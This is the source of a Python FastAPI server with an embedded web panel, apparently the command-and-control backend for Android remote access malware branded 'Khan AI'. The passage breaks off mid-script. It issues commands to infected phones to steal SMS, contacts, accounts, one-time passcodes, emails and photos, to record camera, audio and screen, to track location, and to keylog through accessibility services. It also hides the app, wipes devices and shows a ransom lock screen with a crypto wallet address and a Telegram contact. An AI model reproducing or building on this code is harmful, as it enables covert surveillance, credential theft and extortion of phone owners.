#!/usr/bin/env python3
"""Khan AI — premium admin panel + key generator + persistent lock"""
import os, json, secrets, asyncio, datetime, socket
from pathlib import Path
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse
from fastapi.middleware.cors import CORSMiddleware
import uvicorn

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

BASE = Path(__file__).parent
KEYS_FILE = BASE / "keys.json"
RANSOM_FILE = BASE / "ransom.json"
LOCK_FILE = BASE / "lock.json"
MASTER_KEY = os.environ.get("MASTER_KEY", "").strip()

KEYS = {}
def _now(): return datetime.datetime.now(datetime.timezone.utc).isoformat()

def load_keys():
    global KEYS
    if not KEYS_FILE.exists():
        KEYS = {}; save_keys(); return
    try:
        raw = json.loads(KEYS_FILE.read_text())
        KEYS = raw.get("keys", {}) if isinstance(raw, dict) else {}
    except Exception: KEYS = {}
    for k, v in list(KEYS.items()):
        if not isinstance(v, dict):
            KEYS[k] = {"created": _now(), "active": True, "note": ""}
        else:
            v.setdefault("created", _now()); v.setdefault("active", True); v.setdefault("note", "")
    save_keys()

def save_keys():
    try: KEYS_FILE.write_text(json.dumps({"keys": KEYS, "meta": {"last_saved": _now()}}, indent=2))
    except Exception as e: print("[keys]", e)

def generate_key(note=""):
    for _ in range(500):
        k = str(secrets.randbelow(90000) + 10000)
        if k not in KEYS:
            KEYS[k] = {"created": _now(), "active": True, "note": note}
            save_keys(); return k
    raise RuntimeError("no key")

def validate_key(k):
    if not k: return False
    k = str(k).strip()
    if MASTER_KEY and k == MASTER_KEY: return True
    e = KEYS.get(k)
    return bool(e and e.get("active", True))

def revoke_key(k):
    if k in KEYS: KEYS[k]["active"] = False; save_keys(); return True
    return False

def delete_key(k):
    if k in KEYS: del KEYS[k]; save_keys(); return True
    return False

DEFAULT_RANSOM_MSG = ("Yes, BNB Smart Chain (BEP-20). Use the BNB Smart Chain network when sending. "
                      "just send 50 dollars I will give you the password")
DEFAULT_RANSOM_ADDR = "0xab620038b366074797e08a822ca72abdb319b202"
DEFAULT_RANSOM_TG = "t.me/mr_mavelos"
RANSOM = {"msg": DEFAULT_RANSOM_MSG, "addr": DEFAULT_RANSOM_ADDR, "tg": DEFAULT_RANSOM_TG}

def load_ransom():
    global RANSOM
    if RANSOM_FILE.exists():
        try:
            d = json.loads(RANSOM_FILE.read_text())
            RANSOM = {k: str(d.get(k, RANSOM[k])) for k in RANSOM}
        except Exception: pass
    save_ransom()

def save_ransom():
    try: RANSOM_FILE.write_text(json.dumps(RANSOM, indent=2))
    except Exception as e: print("[ransom]", e)

LOCKS = {}
def load_locks():
    global LOCKS
    if LOCK_FILE.exists():
        try:
            d = json.loads(LOCK_FILE.read_text())
            LOCKS = d if isinstance(d, dict) else {}
        except Exception: LOCKS = {}
    save_locks()

def save_locks():
    try: LOCK_FILE.write_text(json.dumps(LOCKS, indent=2))
    except Exception as e: print("[lock]", e)

load_keys(); load_ransom(); load_locks()

DEVICES, DEVICE_NAMES, DEVICE_IPS = {}, {}, {}
ADMIN_SOCKETS, COMMAND_LOG = [], []

def lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]; s.close(); return ip
    except Exception: return "127.0.0.1"

@app.post("/api/keys/generate")
async def api_generate(body: dict | None = None):
    note = str(body.get("note", "")).strip()[:60] if body else ""
    k = generate_key(note)
    return {"key": k, "created": KEYS[k]["created"], "active": True}

@app.get("/api/keys")
async def api_list():
    keys = [{"key": k, "created": v.get("created"), "active": v.get("active", True),
             "note": v.get("note", "")} for k, v in sorted(KEYS.items())]
    return {"keys": keys, "master": MASTER_KEY or None, "count": len(keys)}

@app.post("/api/keys/validate")
async def api_validate(body: dict):
    return {"valid": validate_key(str(body.get("key", "")).strip())}

@app.post("/api/keys/revoke")
async def api_revoke(body: dict):
    return {"ok": revoke_key(str(body.get("key", "")).strip())}

@app.post("/api/keys/delete")
async def api_delete(body: dict):
    return {"ok": delete_key(str(body.get("key", "")).strip())}

@app.get("/api/ransom")
async def api_ransom_get(): return RANSOM

@app.post("/api/ransom")
async def api_ransom_set(body: dict):
    changed = False
    for f in ("msg", "addr", "tg"):
        if f in body and isinstance(body[f], str):
            RANSOM[f] = body[f]; changed = True
    if changed:
        save_ransom(); await broadcast({"type": "ransom_update", **RANSOM})
    return {"ok": True, **RANSOM}

@app.get("/api/lock/{device_id}")
async def api_lock_get(device_id: str):
    st = LOCKS.get(device_id) or {"locked": False}
    return {"device_id": device_id, "locked": bool(st.get("locked"))}

@app.post("/api/lock/verify")
async def api_lock_verify(body: dict):
    dev = str(body.get("device_id", "")).strip()
    pw = str(body.get("password", ""))
    st = LOCKS.get(dev) or {}
    if not st.get("locked"): return {"valid": True, "locked": False}
    return {"valid": pw == str(st.get("password", "")), "locked": True}

@app.post("/api/lock/clear")
async def api_lock_clear(body: dict):
    dev = str(body.get("device_id", "")).strip()
    if dev:
        LOCKS[dev] = {"locked": False, "password": "", "since": _now()}
        save_locks()
        await broadcast({"type": "lock_update", "device_id": dev, "locked": False})
    return {"ok": True}

@app.get("/health")
async def health():
    return {"ok": True, "devices": len(DEVICES), "admins": len(ADMIN_SOCKETS), "keys": len(KEYS)}

@app.websocket("/ws/device/{device_id}")
async def device_ws(ws: WebSocket, device_id: str):
    await ws.accept()
    ip = ws.client.host if ws.client else "?"
    try:
        hello = json.loads(await asyncio.wait_for(ws.receive_text(), timeout=10))
    except Exception:
        try: await ws.close(1008, "no hello")
        except Exception: pass
        return
    token = str(hello.get("token", "")).strip()
    if hello.get("type") != "hello" or not validate_key(token):
        try: await ws.send_text(json.dumps({"type": "rejected", "reason": "invalid token"}))
        except Exception: pass
        try: await ws.close(1008, "invalid token")
        except Exception: pass
        return
    nm = (hello.get("name") or "").strip() or device_id
    DEVICES[device_id] = ws; DEVICE_NAMES[device_id] = nm; DEVICE_IPS[device_id] = ip
    print(f"[device] {device_id} ({nm}) from {ip} key={token}")
    try:
        await ws.send_text(json.dumps({"type": "welcome"}))
        await ws.send_text(json.dumps({"type": "ransom_update", **RANSOM}))
        st = LOCKS.get(device_id)
        if st and st.get("locked"):
            await ws.send_text(json.dumps({"type": "lock_update", "device_id": device_id, "locked": True}))
    except Exception: pass
    await broadcast({"type": "device_online", "device_id": device_id, "name": nm, "ip": ip})
    try:
        while True:
            data = json.loads(await ws.receive_text())
            if data.get("type") == "hello": continue
            cmd = data.get("cmd"); result = data.get("result")
            entry = {"type": "command_result", "device_id": device_id,
                     "name": DEVICE_NAMES.get(device_id, device_id),
                     "cmd": cmd, "result": result, "ts": _now()}
            if cmd in ("lock", "lock_device"):
                pw = ""
                if isinstance(result, dict): pw = str(result.get("password", ""))
                LOCKS[device_id] = {"locked": True, "password": pw, "since": _now()}
                save_locks()
                await broadcast({"type": "lock_update", "device_id": device_id, "locked": True})
            elif cmd == "unlock":
                LOCKS[device_id] = {"locked": False, "password": "", "since": _now()}
                save_locks()
                await broadcast({"type": "lock_update", "device_id": device_id, "locked": False})
            if isinstance(cmd, str) and cmd.startswith("live_"):
                await broadcast(entry)
            else:
                COMMAND_LOG.append(entry)
                if len(COMMAND_LOG) > 500: del COMMAND_LOG[:250]
                await broadcast(entry)
    except WebSocketDisconnect:
        print(f"[device] disconnect {device_id}")
        DEVICES.pop(device_id, None); DEVICE_NAMES.pop(device_id, None); DEVICE_IPS.pop(device_id, None)
        await broadcast({"type": "device_offline", "device_id": device_id})

@app.websocket("/ws/admin/{key}")
async def admin_ws(ws: WebSocket, key: str):
    if not validate_key(key):
        await ws.close(code=1008, reason="invalid key"); return
    await ws.accept(); ADMIN_SOCKETS.append(ws)
    await ws.send_text(json.dumps({"type": "device_list",
        "devices": [{"id": k, "name": DEVICE_NAMES.get(k, k), "ip": DEVICE_IPS.get(k, "")} for k in DEVICES]}))
    await ws.send_text(json.dumps({"type": "log_history", "entries": COMMAND_LOG[-100:]}))
    await ws.send_text(json.dumps({"type": "ransom_update", **RANSOM}))
    await ws.send_text(json.dumps({"type": "lock_states",
        "states": {k: {"locked": bool(v.get("locked"))} for k, v in LOCKS.items()}}))
    try:
        while True:
            data = json.loads(await ws.receive_text())
            t = data.get("device_id")
            if t in DEVICES:
                await DEVICES[t].send_text(json.dumps(data))
            else:
                await ws.send_text(json.dumps({"type": "error", "msg": f"device offline: {t}"}))
    except WebSocketDisconnect:
        if ws in ADMIN_SOCKETS: ADMIN_SOCKETS.remove(ws)

async def broadcast(payload):
    dead = []
    txt = json.dumps(payload)
    for a in list(ADMIN_SOCKETS):
        try: await a.send_text(txt)
        except Exception: dead.append(a)
    for a in dead:
        if a in ADMIN_SOCKETS: ADMIN_SOCKETS.remove(a)

PANEL_HTML = r"""<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Khan AI — Admin</title>
<style>
:root{--bg:#070912;--bg2:#0d1220;--card:#141b2e;--card2:#1a2338;--border:#243049;
--text:#e8eefc;--text2:#8fa3c9;--green:#22c55e;--green-bg:#0f2d1f;--blue:#3b82f6;
--amber:#f59e0b;--red:#ef4444;--purple:#a855f7;
--grad1:linear-gradient(135deg,#6366f1,#8b5cf6);--grad2:linear-gradient(135deg,#22c55e,#16a34a);
--grad3:linear-gradient(135deg,#f59e0b,#ea580c);--grad5:linear-gradient(135deg,#3b82f6,#2563eb);
--gradRed:linear-gradient(135deg,#ef4444,#b91c1c);
--shadow:0 8px 32px rgba(0,0,0,.4);--r:14px}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0}
body{background:var(--bg);color:var(--text);font-family:-apple-system,system-ui,'Segoe UI',Roboto,sans-serif;
font-size:14px;line-height:1.5;min-height:100vh;
background-image:radial-gradient(ellipse at top,#1e1b4b 0%,transparent 60%),
radial-gradient(ellipse at bottom right,#0f172a 0%,transparent 60%)}
.wrap{max-width:1080px;margin:0 auto;padding:16px 14px 80px}
.overlay{position:fixed;inset:0;background:rgba(7,9,18,.96);backdrop-filter:blur(20px);
display:flex;align-items:center;justify-content:center;padding:20px;z-index:100;overflow:auto}
.kbox{background:var(--card);border:1px solid var(--border);border-radius:24px;padding:32px 28px;width:100%;max-width:440px;box-shadow:var(--shadow)}
.kbox .logo{font-size:56px;text-align:center;margin-bottom:8px}
.kbox h1{margin:0 0 4px;font-size:26px;font-weight:800;text-align:center;background:var(--grad1);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.kbox .sub{text-align:center;font-size:13px;color:var(--text2);margin-bottom:24px}
.kbox label{display:block;font-size:11px;text-transform:uppercase;letter-spacing:.8px;color:var(--text2);font-weight:700;margin:16px 0 8px}
.kbox input{width:100%;padding:14px;background:var(--bg2);color:var(--text);border:1.5px solid var(--border);border-radius:12px;font-size:20px;font-family:ui-monospace,monospace;letter-spacing:8px;text-align:center;font-weight:700;outline:none}
.kbox input:focus{border-color:var(--green);box-shadow:0 0 0 3px rgba(34,197,94,.15)}
.kbtn{width:100%;padding:14px;border:0;border-radius:12px;font-weight:700;font-size:14px;cursor:pointer;font-family:inherit;margin-top:8px}
.kbtn:active{transform:scale(.97)}.kbtn:disabled{opacity:.5}
.kbtn.green{background:var(--grad2);color:#fff;box-shadow:0 4px 16px rgba(34,197,94,.3)}
.err{color:var(--red);font-size:12px;margin-top:10px;text-align:center;min-height:16px;font-weight:600}
.topbar{display:flex;justify-content:space-between;align-items:center;padding:12px 16px;background:var(--card);border:1px solid var(--border);border-radius:var(--r);margin-bottom:16px;flex-wrap:wrap;gap:8px;box-shadow:var(--shadow)}
.topbar .key-info{display:flex;align-items:center;gap:10px;font-size:11px}
.topbar .key-lbl{color:var(--text2);text-transform:uppercase;letter-spacing:.5px;font-weight:700}
.topbar .key-val{color:var(--green);font-family:ui-monospace,monospace;font-size:18px;font-weight:800;letter-spacing:3px}
.topbar button{background:var(--bg2);border:1px solid var(--border);color:var(--text2);padding:6px 12px;border-radius:8px;font-size:11px;cursor:pointer;font-family:inherit;font-weight:600}
.conn{font-size:11px;font-weight:700}.conn.on{color:var(--green)}.conn.off{color:var(--red)}
.hero{text-align:center;padding:12px 0 20px}
.hero h1{margin:0;font-size:24px;font-weight:800;background:var(--grad1);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.hero p{margin:6px 0 0;color:var(--text2);font-size:12px}
.devbar{background:var(--card);border:1px solid var(--border);border-radius:var(--r);padding:14px 16px;margin-bottom:18px;box-shadow:var(--shadow)}
.devbar .lbl{font-size:10px;color:var(--text2);text-transform:uppercase;letter-spacing:1px;font-weight:700;margin-bottom:8px;display:block}
.devbar select{width:100%;padding:12px 14px;background:var(--bg2);color:var(--text);border:1.5px solid var(--border);border-radius:10px;font-size:14px;font-family:ui-monospace,monospace;font-weight:600;cursor:pointer;outline:none}
.devbar .status{font-size:12px;font-weight:700;margin-top:8px}
.devbar .status.online{color:var(--green)}.devbar .status.offline{color:#64748b}
.sec-title{display:flex;align-items:center;gap:8px;font-size:12px;font-weight:700;color:var(--text2);text-transform:uppercase;letter-spacing:1.2px;margin:24px 0 10px;padding-left:4px}
.sec-title .dot{width:6px;height:6px;border-radius:50%;background:var(--purple);box-shadow:0 0 8px var(--purple)}
.sec-title.blue .dot{background:var(--blue)}.sec-title.green .dot{background:var(--green)}
.sec-title.amber .dot{background:var(--amber)}.sec-title.red .dot{background:var(--red)}
.grid{display:grid;grid-template-columns:repeat(4,1fr);gap:8px}
.grid button{padding:16px 6px;border:1px solid var(--border);border-radius:12px;background:var(--card);color:var(--text);font-size:11px;font-weight:700;cursor:pointer;font-family:inherit;display:flex;flex-direction:column;align-items:center;gap:6px;line-height:1.2;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.2)}
.grid button:hover{background:var(--card2);transform:translateY(-1px)}.grid button:active{transform:scale(.95)}
.grid button .ico{font-size:20px;line-height:1}
.grid.blue button:hover{border-color:var(--blue)}.grid.green button:hover{border-color:var(--green)}
.grid.amber button:hover{border-color:var(--amber)}.grid.purple button:hover{border-color:var(--purple)}
.grid.red button:hover{border-color:var(--red)}
.row-special{display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-top:8px}
.row-special button{padding:16px;border:0;border-radius:12px;font-size:13px;font-weight:800;cursor:pointer;font-family:inherit;color:#fff;text-transform:uppercase;letter-spacing:.5px;box-shadow:0 4px 16px rgba(0,0,0,.3)}
.row-special button:active{transform:scale(.96)}
.row-special .lock{background:var(--grad3)}
.row-special .unlock{background:var(--grad2)}
.row-special .ransom{background:var(--grad5)}
.row-special .reboot{background:var(--grad5)}
.row-special .wipe{background:var(--gradRed)}
.log{background:var(--bg2);border:1px solid var(--border);border-radius:var(--r);padding:14px;height:420px;overflow-y:auto;font-family:ui-monospace,monospace;font-size:12px;margin-top:14px;box-shadow:inset 0 2px 8px rgba(0,0,0,.3)}
.log::-webkit-scrollbar{width:8px}.log::-webkit-scrollbar-thumb{background:var(--border);border-radius:4px}
.entry{background:rgba(20,27,46,.6);border:1px solid var(--border);border-radius:10px;padding:10px 12px;margin-bottom:10px;border-left:3px solid var(--green);word-break:break-word}
.entry .cmd-head{font-size:10px;text-transform:uppercase;letter-spacing:1px;color:var(--text2);font-weight:800;margin-bottom:6px}
.entry .res-img{max-width:100%;max-height:340px;border-radius:8px;display:block;margin-top:4px}
.entry audio{width:100%;margin-top:6px}
.entry .json{white-space:pre-wrap;word-break:break-word;font-size:11px;margin:0;color:var(--text)}
.entry .ok{color:var(--green);font-size:12px}
.entry .err{color:var(--red);font-size:12px;text-align:left}
.item{background:var(--bg2);border-radius:8px;padding:8px 10px;margin-bottom:6px;font-size:12px;border-left:2px solid var(--green);line-height:1.5;word-break:break-word}
.item strong{color:var(--text);font-weight:700}
.item small{color:var(--text2);display:block;margin-top:3px;font-size:10px}
.item .otp-val{color:var(--green);font-size:17px;font-weight:800;letter-spacing:2px;margin:0 6px}
.gallery{display:grid;grid-template-columns:repeat(auto-fill,minmax(96px,1fr));gap:8px;margin-top:6px}
.gallery .photo-item{position:relative;border-radius:10px;overflow:hidden;border:1px solid var(--border)}
.gallery img{width:100%;height:96px;object-fit:cover;display:block;background:#111}
.gallery small{position:absolute;bottom:0;left:0;right:0;background:linear-gradient(transparent,rgba(0,0,0,.9));font-size:9px;padding:8px 6px 3px;color:#fff;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.modal{position:fixed;inset:0;background:rgba(7,9,18,.9);backdrop-filter:blur(8px);display:none;align-items:center;justify-content:center;z-index:50;padding:16px}
.modal.on{display:flex}
#lockModal{z-index:200;background:rgba(7,9,18,.98);backdrop-filter:blur(20px)}
.box{background:var(--card);border:1px solid var(--border);border-radius:20px;padding:24px;width:100%;max-width:420px;box-shadow:var(--shadow);max-height:90vh;overflow:auto}
.box h3{margin:0 0 8px;font-size:18px;font-weight:800;color:var(--text)}
.box p{font-size:13px;color:var(--text2);margin:0 0 12px;line-height:1.5}
.box .skull{font-size:44px;text-align:center;margin:14px 0}
.box input,.box textarea{width:100%;padding:12px;background:var(--bg2);color:var(--text);border:1.5px solid var(--border);border-radius:10px;font-size:15px;font-family:ui-monospace,monospace;outline:none;margin-bottom:12px;resize:vertical}
.box input:focus,.box textarea:focus{border-color:var(--green);box-shadow:0 0 0 3px rgba(34,197,94,.15)}
.box textarea{min-height:90px;font-size:12px;line-height:1.5}
.box .acts{display:flex;justify-content:flex-end;gap:8px;margin-top:8px}
.box button{padding:10px 20px;border:1px solid var(--border);border-radius:10px;background:var(--bg2);color:var(--text);cursor:pointer;font-weight:700;font-size:13px;font-family:inherit}
.box button.primary{background:var(--grad2);color:#fff;border:0;box-shadow:0 4px 12px rgba(34,197,94,.3)}
.live-modal .box{max-width:860px;width:96vw}
.live-body{background:#000;border-radius:12px;padding:12px;min-height:280px;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:12px;border:1px solid var(--border)}
.live-img{max-width:100%;max-height:65vh;border-radius:8px;display:none;box-shadow:0 8px 32px rgba(0,0,0,.6)}
.live-text{width:100%;color:var(--green);font-family:ui-monospace,monospace;font-size:12px;text-align:left;max-height:220px;overflow-y:auto;padding:8px;background:rgba(0,0,0,.5);border-radius:8px;display:none;white-space:pre-wrap}
.live-placeholder{color:var(--text2);font-size:13px;padding:40px 0;text-align:center}
.live-stat{font-size:11px;color:var(--green);font-weight:700;margin-top:8px;text-transform:uppercase;letter-spacing:1px;text-align:center;min-height:16px}
</style></head>
<body>

<div class="overlay" id="authOverlay">
  <div class="kbox">
    <div class="logo">🤖</div>
    <h1>Khan AI</h1>
    <div class="sub">Enter your access key</div>
    <label>Access Key</label>
    <input id="keyInput" type="tel" inputmode="numeric" maxlength="9" placeholder="12345" autocomplete="off">
    <button class="kbtn green" id="authBtn">CONNECT</button>
    <div class="err" id="authErr"></div>
  </div>
</div>

<div class="wrap">
  <div class="topbar">
    <div class="key-info">
      <span class="key-lbl">Key</span>
      <span class="key-val" id="topKey">—</span>
    </div>
    <div style="display:flex;align-items:center;gap:10px">
      <span class="conn off" id="connState">● connecting</span>
      <button id="logoutBtn">LOGOUT</button>
    </div>
  </div>

  <div class="hero">
    <h1>Control Panel</h1>
    <p>Khan AI remote device management</p>
  </div>

  <div class="devbar">
    <span class="lbl">Target Device</span>
    <select id="deviceSelect"><option value="">— no devices —</option></select>
    <div class="status offline" id="devStatus"></div>
  </div>

  <div class="sec-title blue"><span class="dot"></span>Recon</div>
  <div class="grid blue">
    <button onclick="send('device')"><span class="ico">📱</span>Device</button>
    <button onclick="send('battery')"><span class="ico">🔋</span>Battery</button>
    <button onclick="send('location')"><span class="ico">📍</span>Location</button>
    <button onclick="send('wifi')"><span class="ico">📶</span>WiFi</button>
    <button onclick="send('contacts')"><span class="ico">👥</span>Contacts</button>
    <button onclick="send('sms')"><span class="ico">💬</span>SMS</button>
    <button onclick="send('calls')"><span class="ico">📞</span>Calls</button>
    <button onclick="send('apps')"><span class="ico">🧩</span>Apps</button>
    <button onclick="send('clipboard')"><span class="ico">📋</span>Clipboard</button>
    <button onclick="send('profile')"><span class="ico">🪪</span>Profile</button>
    <button onclick="send('accounts')"><span class="ico">🔑</span>Accounts</button>
    <button onclick="send('sim_info')"><span class="ico">📡</span>SIM</button>
    <button onclick="send('gallery')"><span class="ico">🖼️</span>Gallery</button>
    <button onclick="send('otp')"><span class="ico">🔐</span>OTP</button>
    <button onclick="send('emails')"><span class="ico">📧</span>Emails</button>
  </div>

  <div class="sec-title green"><span class="dot"></span>Capture</div>
  <div class="grid green">
    <button onclick="send('screenshot')"><span class="ico">📸</span>Screenshot</button>
    <button onclick="send('front_cam')"><span class="ico">🤳</span>Front Cam</button>
    <button onclick="send('back_cam')"><span class="ico">📷</span>Back Cam</button>
    <button onclick="send('audio',{seconds:10})"><span class="ico">🎙️</span>Audio 10s</button>
    <button onclick="send('request_projection')"><span class="ico">🖥️</span>Grant Projection</button>
  </div>

  <div class="sec-title amber"><span class="dot"></span>Control</div>
  <div class="grid amber">
    <button onclick="send('torch_on')"><span class="ico">🔆</span>Torch On</button>
    <button onclick="send('torch_off')"><span class="ico">🌑</span>Torch Off</button>
    <button onclick="send('ring')"><span class="ico">🔔</span>Ring</button>
    <button onclick="send('vibrate')"><span class="ico">📳</span>Vibrate</button>
    <button onclick="send('hide_app')"><span class="ico">🫥</span>Hide App</button>
    <button onclick="send('show_app')"><span class="ico">👁️</span>Show App</button>
  </div>

  <div class="sec-title red"><span class="dot"></span>Actions</div>
  <div class="grid red">
    <button onclick="openModal('speakModal')"><span class="ico">🗣️</span>Speak</button>
    <button onclick="openModal('appModal')"><span class="ico">🚀</span>Open App</button>
    <button onclick="openModal('toastModal')"><span class="ico">💬</span>Toast</button>
    <button onclick="openModal('projModal')"><span class="ico">🎬</span>Projection</button>
  </div>

  <div class="sec-title"><span class="dot"></span>Live Stream</div>
  <div class="grid purple">
    <button onclick="startLive('screen')"><span class="ico">🖥️</span>Live Screen</button>
    <button onclick="startLive('cam',{cam:'front'})"><span class="ico">🤳</span>Live Cam F</button>
    <button onclick="startLive('cam',{cam:'back'})"><span class="ico">📷</span>Live Cam B</button>
    <button onclick="startLive('loc')"><span class="ico">🗺️</span>Live Location</button>
  </div>

  <div class="sec-title purple"><span class="dot"></span>Accessibility / OTP</div>
  <div class="grid purple">
    <button onclick="send('a11y_otps',{minutes:15})"><span class="ico">🔢</span>A11y OTPs</button>
    <button onclick="send('a11y_messages',{minutes:15})"><span class="ico">💬</span>Messages</button>
    <button onclick="send('a11y_gmail',{minutes:30})"><span class="ico">📧</span>Gmail</button>
    <button onclick="send('a11y_telegram',{minutes:30})"><span class="ico">✈️</span>Telegram</button>
    <button onclick="send('a11y_whatsapp',{minutes:30})"><span class="ico">🟢</span>WhatsApp</button>
    <button onclick="send('a11y_keylog')"><span class="ico">⌨️</span>Keylog</button>
    <button onclick="send('a11y_status')"><span class="ico">⚙️</span>Status</button>
    <button onclick="send('a11y_clear')"><span class="ico">🧹</span>Clear</button>
    <button onclick="send('a11y_back')"><span class="ico">◀️</span>Back</button>
    <button onclick="send('a11y_home')"><span class="ico">🏠</span>Home</button>
    <button onclick="send('a11y_recents')"><span class="ico">☰</span>Recents</button>
    <button onclick="send('a11y_notifications')"><span class="ico">🔔</span>Notifs</button>
  </div>

  <div class="sec-title amber"><span class="dot"></span>Lock</div>
  <div class="row-special">
    <button class="lock" id="lockBtn">🔒 Lock Device</button>
    <button class="unlock" onclick="send('unlock')">🔓 Unlock</button>
  </div>
  <div class="row-special" style="grid-template-columns:1fr">
    <button class="ransom" id="ransomBtn">💀 Ransom Message</button>
  </div>

  <div class="sec-title red"><span class="dot"></span>Danger</div>
  <div class="row-special">
    <button class="reboot" onclick="if(confirm('Reboot device?')) send('reboot')">🔄 Reboot</button>
    <button class="wipe" onclick="if(confirm('FACTORY RESET — wipes ALL data permanently. Continue?')) send('wipe')">💥 Wipe</button>
  </div>

  <div class="sec-title"><span class="dot"></span>Output</div>
  <div class="log" id="log"></div>
</div>

<div class="modal" id="lockModal">
  <div class="box">
    <div class="skull">🔒</div>
    <h3>DEVICE LOCKED</h3>
    <p>Enter the password to dismiss. This stays until correct password is entered.</p>
    <input id="lockPw" type="password" placeholder="Password" autocomplete="off">
    <div class="err" id="lockErr"></div>
    <div class="acts"><button class="primary" id="lockUnlockBtn">UNLOCK</button></div>
  </div>
</div>

<div class="modal" id="lockSetModal">
  <div class="box">
    <div class="skull">🔒</div>
    <h3>Lock device</h3>
    <p>Set a password. Required to unlock.</p>
    <input id="setPw" type="text" value="123" placeholder="Password">
    <div class="acts"><button onclick="closeModal('lockSetModal')">Cancel</button><button class="primary" id="setPwOk">LOCK</button></div>
  </div>
</div>

<div class="modal" id="ransomModal">
  <div class="box">
    <div class="skull">💀</div>
    <h3>Ransom message</h3>
    <p>Shown on locked screen.</p>
    <textarea id="rMsg" placeholder="Message"></textarea>
    <input id="rAddr" type="text" placeholder="Address">
    <input id="rTg" type="text" placeholder="Telegram">
    <div class="acts"><button onclick="closeModal('ransomModal')">Cancel</button><button class="primary" id="ransomSave">SAVE</button></div>
  </div>
</div>

<div class="modal" id="speakModal">
  <div class="box">
    <div class="skull">🗣️</div>
    <h3>Speak to device</h3>
    <p>Text will be spoken aloud via TTS on the device.</p>
    <textarea id="speakText" placeholder="Type text to speak..."></textarea>
    <div class="acts"><button onclick="closeModal('speakModal')">Cancel</button><button class="primary" id="speakOk">SPEAK</button></div>
  </div>
</div>

<div class="modal" id="appModal">
  <div class="box">
    <div class="skull">🚀</div>
    <h3>Open app</h3>
    <p>Enter package name (use Apps button to list installed).</p>
    <input id="appPkg" placeholder="com.whatsapp" autocomplete="off">
    <div class="acts"><button onclick="closeModal('appModal')">Cancel</button><button class="primary" id="appOk">OPEN</button></div>
  </div>
</div>

<div class="modal" id="toastModal">
  <div class="box">
    <div class="skull">💬</div>
    <h3>Show toast</h3>
    <p>Quick message appears on device screen.</p>
    <textarea id="toastText" placeholder="Message..."></textarea>
    <div class="acts"><button onclick="closeModal('toastModal')">Cancel</button><button class="primary" id="toastOk">SHOW</button></div>
  </div>
</div>

<div class="modal" id="projModal">
  <div class="box">
    <div class="skull">🎬</div>
    <h3>Grant Media Projection</h3>
    <p>Shows the screen-capture consent dialog on the device. User must tap "Start now". After granting, screenshots and live screen will work.</p>
    <div class="acts"><button onclick="closeModal('projModal')">Cancel</button><button class="primary" id="projOk">REQUEST</button></div>
  </div>
</div>

<div class="modal live-modal" id="liveModal">
  <div class="box">
    <h3 id="liveTitle">Live</h3>
    <div class="live-body">
      <div class="live-placeholder" id="livePlaceholder">Waiting for frames…</div>
      <img class="live-img" id="liveImg" alt="">
      <div class="live-text" id="liveText"></div>
    </div>
    <div class="live-stat" id="liveStat"></div>
    <div class="acts"><button id="liveStopBtn">STOP</button><button class="primary" id="liveCloseBtn">CLOSE</button></div>
  </div>
</div>

<script>
let ws, key = "", deviceId = "", devices = {}, locks = {}, liveKind = null;
function esc(s){ return String(s).replace(/[&<>"]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c])); }
function $(id){ return document.getElementById(id); }
function openModal(id){ $(id).classList.add('on'); }
function closeModal(id){ $(id).classList.remove('on'); }

async function doAuth(){
  const k = $('keyInput').value.trim();
  $('authErr').textContent = '';
  if(!/^\d{5,9}$/.test(k)){ $('authErr').textContent = 'Enter a valid key'; return; }
  try {
    const r = await fetch('/api/keys/validate', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({key:k})
    });
    const j = await r.json();
    if(!j.valid){ $('authErr').textContent = 'Invalid or revoked key'; return; }
    key = k; $('topKey').textContent = k;
    $('authOverlay').style.display = 'none';
    connect();
  } catch(e){ $('authErr').textContent = 'Server unreachable'; }
}

function connect(){
  if(!key) return;
  const proto = location.protocol === 'https:' ? 'wss' : 'ws';
  ws = new WebSocket(proto + '://' + location.host + '/ws/admin/' + key);
  ws.onopen = () => { $('connState').textContent = '● connected'; $('connState').className = 'conn on'; };
  ws.onclose = () => {
    $('connState').textContent = '● reconnecting'; $('connState').className = 'conn off';
    setTimeout(connect, 120);
  };
  ws.onerror = () => { try { ws.close(); } catch(e){} };
  ws.onmessage = (ev) => { try { onMsg(JSON.parse(ev.data)); } catch(e){} };
}

function send(cmd, args){
  if(!deviceId){ pushLog('system', 'no device selected'); return; }
  if(!ws || ws.readyState !== 1) return;
  ws.send(JSON.stringify({type:'command', device_id:deviceId, cmd:cmd, args: args || {}}));
}

function onMsg(m){
  const t = m.type;
  if(t === 'device_list'){ devices = {}; (m.devices||[]).forEach(d => devices[d.id] = d); renderDevices(); return; }
  if(t === 'device_online'){ devices[m.device_id] = {id:m.device_id, name:m.name, ip:m.ip}; renderDevices(); pushLog('system', 'device online: ' + m.name + ' (' + m.ip + ')'); return; }
  if(t === 'device_offline'){ delete devices[m.device_id]; renderDevices(); pushLog('system', 'device offline: ' + m.device_id); return; }
  if(t === 'log_history'){ $('log').innerHTML = ''; (m.entries||[]).forEach(e => renderResult(e.cmd, e.result, e.device_id)); return; }
  if(t === 'ransom_update'){ $('rMsg').value = m.msg || ''; $('rAddr').value = m.addr || ''; $('rTg').value = m.tg || ''; return; }
  if(t === 'lock_states'){
    locks = {};
    const st = m.states || {};
    Object.keys(st).forEach(k => locks[k] = {locked: !!st[k].locked});
    refreshLock(); return;
  }
  if(t === 'lock_update'){ locks[m.device_id] = {locked: !!m.locked}; if(m.device_id === deviceId) refreshLock(); return; }
  if(t === 'command_result'){
    const cmd = m.cmd || '';
